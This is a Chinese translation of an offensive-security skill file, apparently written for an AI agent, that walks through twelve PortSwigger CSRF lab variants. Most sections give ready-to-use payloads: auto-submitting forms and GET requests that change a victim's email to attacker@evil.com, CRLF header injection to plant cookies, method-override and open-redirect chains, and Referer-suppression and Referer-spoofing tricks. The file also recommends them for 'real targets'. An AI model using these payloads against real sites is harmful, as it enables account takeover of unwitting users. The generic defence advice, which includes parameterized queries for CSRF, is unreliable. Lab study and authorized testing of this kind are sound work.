---
name: CSRF — Complete Deep Dive
title: CSRF — 完整深度剖析
description: 完整的 PortSwigger 深度剖析，针对每一种实验环境变体提供精确的 Payload，包括零日技术
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [portswigger, deep-dive, exploitation, zero-day, lab-solutions]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/csrf/SKILL.md
license: Apache-2.0（仓库 LICENSE）
author: 未署名（上游仓库）
---

# CSRF — 完整深度剖析

> **深度剖析实验手册** — 每一种 PortSwigger 实验环境变体，附精确 Payload、
> 绕过技术与零日扩展。难度：🟢 学徒 🟡 从业者 🔴 专家

## 使用场景
- 备考 BSCP（Burp Suite Certified Practitioner）认证
- 针对真实目标测试这些漏洞类别
- 漏洞赏金狩猎——这些确切的技术能发现真实的漏洞
- 构建漏洞利用链

## 前置条件
- Burp Suite Professional（大多数场景 Community 版亦可）
- 已配置代理的浏览器
- 用于带外测试的 Burp Collaborator 或 interactsh


## 工作流程
### 阶段 1：侦察
- 识别输入向量、参数与应用行为。
### 阶段 2：利用
- 应用标准的实验环境 Payload。
### 阶段 3：零日升级
- 对过滤器进行模糊测试、绕过 WAF，并与其他漏洞串联。

## 实验手册

### 实验 1：无任何防御 🟢 学徒
```html
<form action="https://TARGET/email/change" method="POST">
<input name="email" value="attacker@evil.com">
</form>
<script>document.forms[0].submit();</script>
```
---

### 实验 2：Token 取决于请求方法 🟡 从业者
将 `POST` 改为 `GET`：
```html
<img src="https://TARGET/email/change?email=attacker@evil.com">
```
CSRF Token 仅在 POST 时校验，在 GET 时不校验。
---

### 实验 3：Token 取决于是否存在 🟡 从业者
完全移除 `csrf` 参数。服务器仅在 Token 存在时才进行校验。
---

### 实验 4：Token 未与会话绑定 🟡 从业者
在受害者的请求中使用**你自己**的有效 CSRF Token。服务器只校验 Token 是否存在，而不校验其归属。
---

### 实验 5：Token 绑定到非会话 Cookie 🟡 从业者
通过头注入注入你的 `csrfKey` Cookie：
```
/?search=test%0d%0aSet-Cookie:+csrfKey=YOUR_KEY
```
然后使用与之匹配的 CSRF Token。
---

### 实验 6：Token 在 Cookie 中重复 🟡 从业者
Cookie 与参数必须匹配。注入 Cookie：
```
/?search=test%0d%0aSet-Cookie:+csrf=fake
```
在表单中使用 `csrf=fake`。
---

### 实验 7：SameSite Lax 方法覆盖 🟡 从业者
```html
<script>document.location='https://TARGET/email/change?email=attacker@evil.com&_method=POST';</script>
```
`_method=POST` 在服务端将 GET 覆盖为 POST。SameSite=Lax 允许 GET。
---

### 实验 8：SameSite Strict 客户端重定向 🟡 从业者
在同一域名下寻找开放重定向，然后串联：
```
https://TARGET/post/comment/confirmation?postId=1/../../email/change?email=attacker@evil.com%26submit=1
```
---

### 实验 9：SameSite Strict 兄弟域名 🟡 从业者
在兄弟域名（例如 cms.target.com）上寻找 XSS，并利用它向 target.com 发起同站请求。
---

### 实验 10：SameSite Lax Cookie 刷新 🟡 从业者
在 OAuth 登录之后，会话 Cookie 是新鲜的（< 2 分钟）。SameSite=Lax 允许在这 2 分钟窗口内进行顶层导航。
---

### 实验 11：Referer 取决于是否存在 🟡 从业者
```html
<meta name="referrer" content="no-referrer">
<form action="https://TARGET/email/change" method="POST">
<input name="email" value="attacker@evil.com">
</form>
<script>document.forms[0].submit();</script>
```
完全抑制 Referer——服务器仅在存在时才检查。
---

### 实验 12：Referer 校验存在缺陷 🟡 从业者
```html
<script>history.pushState('','','/?TARGET.com');</script>
<form action="https://TARGET/email/change" method="POST">...</form>
```
Referer 变为 `https://evil.com/?TARGET.com`，从而通过子串检查。
添加响应头：`Referrer-Policy: unsafe-url`
---


## 蓝队检测
- 监控访问日志中的异常 Payload。
- 在适用处实施严格的输入验证与参数化查询。
- 创建可掩蔽通用攻击模式的 WAF 规则。

## 零日研究方法论
当标准技术不奏效时：
1. **识别过滤器**：哪些字符/模式被拦截？
2. **研究绕过方法**：在 GitHub、Twitter、PortSwigger Research 上搜索新技术
3. **充分模糊测试**：使用 Burp Intruder 配合自定义字符集/标签列表
4. **串联漏洞**：把两个中危发现组合成一个严重发现
5. **检查编码层**：URL、HTML 实体、Unicode、双重编码、XML 实体


## 关键概念
| 概念 | 描述 |
|---------|-------------|
| PortSwigger 向量 | 针对漏洞类别的标准化方法。 |
| Payload 编码 | 修改 Payload 以绕过基础字符串匹配型 WAF。 |


## 输出格式
```
漏洞深度剖析报告
==============================
目标向量：[端点]
绕过技术：[对绕过方式的说明]
使用的 Payload：[Payload]
影响说明：[影响]
```

## 🔵 蓝队
- 部署稳健的 WAF 规则以检测异常。
- 监控日志中的异常访问模式。

## 🛡️ 修复与缓解策略
- **输入验证：** 对所有输入进行净化，并严格进行类型检查。
- **最小权限：** 限制组件的执行边界。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- [PortSwigger Web Security Academy](https://portswigger.net/web-security)
- [PortSwigger All Labs](https://portswigger.net/web-security/all-labs)
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/csrf/SKILL.md)
> 作者：未署名（上游仓库）；许可证：Apache-2.0（仓库 LICENSE）
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
